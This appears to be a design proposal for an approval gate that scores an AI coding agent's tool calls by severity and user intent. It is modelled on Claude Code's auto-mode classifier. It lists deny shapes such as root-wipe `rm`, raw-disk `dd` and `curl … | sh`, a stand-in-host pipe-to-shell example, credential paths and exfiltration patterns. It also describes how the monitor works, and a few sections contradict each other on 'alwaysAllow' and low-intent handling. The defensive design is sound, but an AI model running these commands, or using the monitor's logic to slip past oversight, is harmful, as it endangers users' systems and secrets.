# Design: delegated approvals v2 — severity × intent verdicts (#92 follow-up)

Status: PROPOSAL (not implemented). Predecessor: `design-delegated-approvals.md`
(v1 shipped: single SystemOne call, three questions, 0.9 confidence gate).
Source of the shape: Claude Code auto mode as dissected by Martin Monperrus
(2026-10) — two-stage judge, tiered policy verdicts, explicit-intent
override, deterministic deny before the model, local pre-filter — re-expressed
on the SystemOne decision-model wire (no prose-policy prompting).

## Why replace the v1 verdict

v1 auto-allows only when BOTH `pick` and `covered` confidence ≥ 0.9. Live
calibration of `decision-model-preview`: trivial commands score ≥0.9, a
web_search 0.87, an exactly-matching ffmpeg pipeline **0.40** — the model's
confidence ceiling on multi-step commands sits near 0.5, so at 0.9 the
delegate degenerates to "trivial only". Bailian's docs set no threshold
guidance; industry practice says calibrate, don't copy numbers. Claude
Code's auto mode side-steps the problem entirely: **no numeric confidence
gate — a rule-policy verdict with an explicit-intent override.** That is
the shape to adopt, spoken in SystemOne's structured dialect.

## The verdict model

Four enforcement layers, in precedence order (v1 keeps 1; 2–4 are new):

1. **Deterministic floor (unchanged).** `neverAllow` substrings over
   title+input, PLUS a small platform-authored default set
   (`rm -rf /`-shaped roots, `curl … | sh` shapes, chmod-on-/). Runs
   before anything else; hard-denies on every target. This is Claude
   Code's `permissions.deny`-before-the-classifier, same idea we already
   had. The platform default set stays MINIMAL — only
   catastrophic-and-irreversible shapes (root-wipe `rm -rf /` forms,
   `mkfs`/`dd` to raw disks, recursive chmod on `/`). Two things are
   deliberately NOT floored: credential READS, and `curl|sh`-shaped
   remote-code execution — the official installers for Docker, rustup,
   nvm, Homebrew are ALL pipe-to-shell, so "帮我安装 docker" must not
   hard-deny. Both sit at severity 6 where named intent can clear them
   (Claude Code's soft-tier treatment); only data flowing OUT (severity 7)
   is intent-proof.
2. **Local pre-filter (new, no model call) — metadata commands only.**
   The trial draft allowlisted `cat`/`grep`/`find` and review caught two
   holes: any content reader auto-allows `cat ~/.ssh/id_rsa` / `cat .env`
   (read-only ≠ safe when secrets are contents), and `find -exec` executes
   arbitrary commands with no shell metacharacter at all. The allowlist is
   therefore **non-content, verb-pinned**: `pwd echo which`, `ls` with
   paths inside the working area, `git status | git diff | git log`
   (verb-matched, not any-git). Guards: single command, bounded length, no
   metacharacters (`; | & > <`), no sudo/env prefixes, no
   sensitive-name substring in the args. **Content readers
   (`cat head tail grep rg wc stat file`) and `find` are NEVER
   pre-filter-allowed** — they always see the model, where severity 6
   grades credential-shaped reads regardless of how innocuous the verb
   looks. Read-kind TOOLS (Read/Grep/Glob) are pre-filter-allowed only
   when their paths sit INSIDE the working area and carry no
   sensitive-name substring — outside-workspace reads are exactly the
   ones that card, so they always see the model (grade 3, or 6 when the
   path is credential-shaped). Anything the matcher is
   unsure about falls through to the model. (Monperrus: only ~1 of 6 Bash
   calls reached Claude Code's classifier — the cheap tier is worth
   having, it just has to be metadata-only.)
3. **One SystemOne call (questions change, wire does not).** Answers all
   questions in one forward pass — Claude Code needs two model calls
   because stage 2 needs generation budget; SystemOne computes every
   answer anyway, so the "stages" become decision logic over structured
   answers:
   - `severity` — **score 1..7**, instructions: *"grade the harm if this
     call runs, IGNORING user intent — intent is judged separately."*
     criteria = the policy digest below (bounded ~2–3K chars — NOT a 75K
     prose policy).
   - `intent` — **noul**: *"does the user's own message directly call
     for what this command EVIDENTLY does — the named operation/target
     matching the command's evident purpose (an installer domain that
     matches the requested tool, the named file matching the path being
     written)? A vague broader goal ('clean up', 'research this') does
     NOT count, and a mismatch (user asked for docker, command fetches
     an unrelated domain) scores low."* Literal command-string matching
     is NOT required — "帮我安装 docker" must score high intent for
     `curl -fsSL https://get.docker.com | sh`, while the same user ask
     with `curl https://unrelated.example/x | sh` scores low. Installer
     domains must be the OFFICIAL source for the named tool — lookalike
     or unofficial-mirror domains score low (design review). (Claude
     Code's `[named+specifics]` tier, worded for outcome-matching.)
   - `why` — choice, unchanged denial-reason taxonomy (reason channel).

   **Wire budget (checked against the Jev/Bailian SystemOne constraints):**
   3 questions (≤16); `severity` is a 7-level score — the official
   recommended band is 3–7 levels, so we sit AT the edge (finer
   granularity would mean a second score question, never an 8th level);
   `why` carries 6 options (≤255 per choice question); `intent` (noul)
   has none; the state + criteria stay far under the 65,536-token context
   cap. The whole policy is the SEVEN severity level descriptions — not
   one choice-option per rule (the 88-rules-as-options reading of Claude
   Code was considered and dropped: verdicts are code-enforced over
   severity × intent).

4. **Deterministic verdict matrix (the confidence gate is deleted).**
   Enforced by OUR code over the answers — the model never applies
   free-form rules:

   | severity | intent ≥ 0.6 | intent < 0.6 |
   | --- | --- | --- |
   | 1–2 (routine) | allow_once | allow_once (intent not consulted) |
   | 3–6 (everything in between) | allow_once | escalate (advisory) |
   | 7 (exfiltration-shaped) | deny | deny |

   Design-review outcome (2026-10-29): 5–6 with low intent ESCALATES to the
   human rather than hard-denying (Claude Code denies; we choose the
   conservative reading — attacks concentrate at 6–7 where intent-matching
   already blocks them, while a clumsy unnamed `rm` deserves a human look).
   Consequence: rows 3–6 collapse into one behaviour — severity still buys
   distribution shape, advisory wording, and the 7-tier hard denial.
   A 7-denial keeps the v1 target semantics: claude-code hard-denies with
   the `why` reason via `_meta.denyMessage`; every other target renders it
   as an advisory beside the human card (never an unexplained stop).

   Any answer's `confidence` < the (repurposed) floor ⇒ escalate —
   fail-closed on uncertainty, not on policy.

### Severity scale (the policy digest, as score criteria)

The scale keys on **effect × location × target-shape — never on the tool
name, and never on WHY the card appeared.** Two card-supply facts drive
the wording (design review): a Read/Grep/Glob that CARDS is by nature
reading outside the working area (in-workspace reads never card), and a
Write/Edit that cards under a strict write-policy (Manual / prompt-per-
write) is often just an ordinary in-workspace write the MODE asked about
— a strict mode does not raise the grade. Consequence worth stating: with
delegated approvals ON, an in-workspace Edit under Manual mode grades 2
and auto-allows — delegation deliberately overrides prompt-per-write for
routine writes.

Levels (examples span the tool classes, not just Bash):

1. read/list inside the working area — in-workspace Read, Glob, Grep;
   `ls`, `git status` (normally never carded; pre-filter tier)
2. reversible write inside the working area — in-workspace Write/Edit
   (even when a strict mode carded it), `touch`, scratch files
3. external reads / idempotent GETs — web search, fetch public info;
   NON-sensitive reads OUTSIDE the working area (the card-carrying
   Read/Grep/Glob case)
4. stateful but bounded effects — mainstream package installs (the model
   judges commonness: requests/express/ffmpeg-class names); API POST
   creating data
5. destructive or hard-to-reverse actions — delete/overwrite, writes
   OUTSIDE the working area, force-push, schema drops; installs of
   UNRECOGNIZED packages (obscure names, typosquat shapes — the
   supply-chain band)
6. privilege- or credential-adjacent, in ANY tool class — sudo; reads of
   credential-shaped paths (`.ssh/`, `.env`, `.aws/`, gcloud, `*.pem`,
   `.netrc`, `.npmrc`, `.git-credentials`, `/etc/shadow`, `~/.hnx/` —
   via Read/Grep/cat alike); remote-code-execution shapes
   (`curl`/`wget` piped into `sh`/`bash` — intent judges whether the
   SOURCE matches what the user asked to install)
7. exfiltration-shaped — secrets or files sent OUTWARD (credential
   material in a request body/URL to an unrelated host, uploading key
   files). Direction matters: pipe-to-shell brings code IN (severity 6);
   only data flowing OUT is intent-proof here. This is Claude Code's
   single hard rule (Data Exfiltration) mapped to our scale.

Criteria descriptions use the OBJECT form for confusable pairs
(`what` / `not_for` / `examples`, per the official guidance that
descriptions must separate confusable options): 6 vs 7 (code IN vs data
OUT) and 3 vs 5 (outside-read vs outside-write) each carry an explicit
`not_for` naming their neighbour.

Confidence semantics (Jev/Bailian wire): `confidence` is computed from
how FLAT the answer's probability distribution is. Two consequences:
(a) the repurposed answer-quality floor literally reads "distribution too
flat to trust" — exactly the fail-closed uncertainty guard we want; and
(b) it retroactively explains v1's calibration pain: a two-option `pick`
gives the model no room to express structure, so complex commands sat on
flat distributions (0.40). The 7-level scale is the fix, not a threshold
tweak.

## Configuration

- `chatApprovals.neverAllow` — unchanged (floor, now + platform
  defaults); it remains the ONLY machine-level policy field (a platform
  `alwaysAllow` was considered and dropped in review: 5–6 escalates to
  the human anyway, and the card's own persistent "always allow" option —
  plus the adapter's durable rules — already covers routine-but-shaped
  workflows like the sudo-docker deploy sandbox).
- `chatApprovals.confidenceThreshold` — REPURPOSED from the allow gate to
  the answer-quality floor (default drops 0.9 → 0.6); it now only guards
  "did the model understand the question", never "is this allowed".
- Band constants are ENV-configured server constants (repo config.ts
  pattern), not machine-level knobs (design review: bands mis-tuned
  per-machine degrade safety silently): `APPROVALS_INTENT_THRESHOLD`
  (0.6), `APPROVALS_ANSWER_CONFIDENCE_FLOOR` (0.6),
  `APPROVALS_PROMPT_WINDOW` (8), `APPROVALS_PROMPT_CHAR_CAP` (600).


## What we deliberately do NOT adopt from Claude Code

- The ~75K-char prose policy / 88 rules — a 7-line severity digest with
  code-enforced bands instead (their judge burned 27× the agent's prompt
  tokens, mostly policy cache reads).
- CLAUDE.md / repo-fact injection — the state stays the owner's prompts +
  the bounded tool view (v1 context hygiene unchanged).
- Their no-"ask" posture — the human card stays visible and answerable
  beside every delegated decision (relay-then-gate unchanged).

## Scope of implementation

- `packages/server/src/realtime/approvals-gate.ts` — new questions +
  verdict matrix + pre-filter module (`approvals-prefilter.ts`, pure,
  unit-tested with the allowlist/deny-shape tables). No new
  machine-policy fields (alwaysAllow was dropped).
- No daemon change; no wire/schema change. Web: the advisory line gains a
  severity/intent phrasing (one i18n pair); settled lines unchanged.
- Tests: verdict matrix table, pre-filter matcher, floor regression,
  fail-closed on low-confidence answers, payload pins (unchanged state).
- Calibration pass: re-run the three live samples (touch / web_search /
  ffmpeg) and pin the new verdicts in the wiki.

## Open questions

0. RESOLVED (later rulings): no platform `alwaysAllow` (the human's
  card-level persistent allow covers it); the severity scale is
  TOOL-CLASS-NEUTRAL (effect × location × target-shape — a strict
  write-mode does not raise an in-workspace write's grade; card-carrying
  reads are outside-workspace by nature).
0. RESOLVED (2026-10-29 rulings): common-package installs grade 4 /
  unrecognized grade 5 (model judges commonness); 5–6 low-intent
  ESCALATES (only 7 hard-denies); band constants are ENV constants;
  installer intent requires the official source; the prompt window widens
  to 8 × 600 head/tail-cut; a machine `alwaysAllow` pre-allow layer joins
  the stack for routine-but-6-shaped workflows (the dev-sandbox case).
0. RESOLVED (earlier reviews): the pre-filter must not auto-allow secret
   reads — content-reading verbs and `find` are excluded from the no-model
   allowlist (see layer 2); credential reads grade severity 6 at the model.
   RESOLVED (2nd review): `curl|sh` is NOT floored — official installers
   (Docker/rustup/nvm/brew) are pipe-to-shell; it grades severity 6 and
   the intent question judges outcome-matching (asked-for-docker vs
   unrelated-domain).
1. Is severity 4-with-intent → auto-allow right for package installs on
   the assistant axis (no per-machine policy there yet)?
2. Should `intent < 0.6` at severity 5–6 auto-DENY (current proposal, may
   surprise) or escalate with a strong reject-leaning advisory (v1
   behavior)? Claude Code denies; our v1 escalated.
3. Expose the intent cutoff / severity bands per machine at ship time, or
   keep them code constants until someone asks?
